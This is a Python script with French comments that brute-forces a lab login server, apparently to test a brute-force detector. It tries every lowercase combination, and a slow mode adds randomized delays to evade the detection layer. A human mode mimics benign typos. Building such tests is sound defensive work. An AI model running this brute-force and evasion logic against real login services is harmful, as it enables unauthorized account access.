"""SW3 - Script d'attaque de test (brute-force par combinaisons sur le login).

Vise UNIQUEMENT ton propre serveur de login (sw3_server.py), sur ton reseau de labo isole.
C'est le script qui joue le role du PC1 : il essaie des combinaisons a, b, c... aa, ab...
jusqu'a trouver le mot de passe, OU jusqu'a etre arrete par le detecteur.

  python sw3_attack.py --url http://10.224.145.51:8000           # attaque rapide (couche IA)
  python sw3_attack.py --url http://10.224.145.51:8000 --slow    # attaque lente (couche horaire)
  python sw3_attack.py --url http://10.224.145.51:8000 --human   # un humain, ne declenche rien

Le serveur renvoie 401 pour un mauvais mot de passe ET une fois l'IP verrouillee (aveugle
total) : l'attaquant ne sait pas pourquoi il echoue. Seul un 200 signale un vrai succes."""
import sys, time, string, argparse, itertools, urllib.request, urllib.error

ALPHABET = string.ascii_lowercase          # meme alphabet que les mots de passe de test (a-z)
MAX_TRIES = 5000                           # garde-fou pour la demo

def combinations():
    """Genere a, b, ... z, aa, ab, ... dans l'ordre (brute-force pur)."""
    for length in itertools.count(1):
        for combo in itertools.product(ALPHABET, repeat=length):
            yield "".join(combo)

def try_login(url, user, password, timeout=5):
    import json
    data = json.dumps({"user": user, "password": password}).encode()
    req = urllib.request.Request(url + "/login", data=data,
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = json.loads(r.read() or b"{}")
            return r.status, bool(body.get("ok"))
    except urllib.error.HTTPError as e:
        return e.code, False
    except urllib.error.URLError as e:
        sys.exit(f"[attaque] serveur injoignable a {url} ({e.reason})\n"
                 f"  -> lance d'abord le serveur sur le Pi.")

def attack(url, user, delay, slow):
    mode = "LENTE (evasion)" if slow else "rapide"
    print(f"--- ATTAQUE brute-force par combinaisons sur {url}")
    print(f"    user={user}, mode={mode}, {delay}s entre essais ---\n")
    import random
    gen = combinations()
    for i in range(1, MAX_TRIES + 1):
        pwd = next(gen)
        code, ok = try_login(url, user, pwd)
        if ok:
            print(f"essai {i:>4} '{pwd}' -> 200 TROUVE")
            print(f"\n[resultat] mot de passe trouve en {i} essais : le detecteur n'a pas bloque a temps.")
            return
        # affiche 1 essai sur 20 pour ne pas noyer la console, + les premiers
        if i <= 8 or i % 20 == 0:
            print(f"essai {i:>4} '{pwd}' -> {code}")
        time.sleep(delay + (random.uniform(0, delay) if slow else 0))
    print(f"\n[resultat] {MAX_TRIES} essais atteints sans trouver.")
    print("Note : avec le detecteur actif, l'IP est verrouillee bien avant, donc 401 partout")
    print("et le mot de passe (meme court) n'est JAMAIS atteint. L'attaque echoue.")

def human(url, user):
    print(f"--- HUMAIN sur {url} : 3 fautes lentes et irregulieres ---\n")
    for i, (pwd, wait) in enumerate([("admi", 11), ("adminn", 7), ("admln", 0)], 1):
        code, ok = try_login(url, user, pwd)
        print(f"faute {i} '{pwd}' -> {code}")
        time.sleep(wait)
    print("\n[resultat] un humain lent et irregulier n'est PAS bloque : aucune alerte.")

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="SW3 - attaque brute-force par combinaisons")
    ap.add_argument("--url", default="http://127.0.0.1:8000", help="URL du serveur de login")
    ap.add_argument("--user", default="admin", help="nom d'utilisateur vise")
    ap.add_argument("--delay", type=float, help="secondes entre essais (defaut: 0.3 rapide, 4 lent)")
    ap.add_argument("--slow", action="store_true", help="attaque lente pour evader la couche IA")
    ap.add_argument("--human", action="store_true", help="joue un humain, ne declenche rien")
    args = ap.parse_args()
    url = args.url.rstrip("/")
    if args.human:
        human(url, args.user)
    else:
        delay = args.delay if args.delay is not None else (4.0 if args.slow else 0.3)
        attack(url, args.user, delay, args.slow)
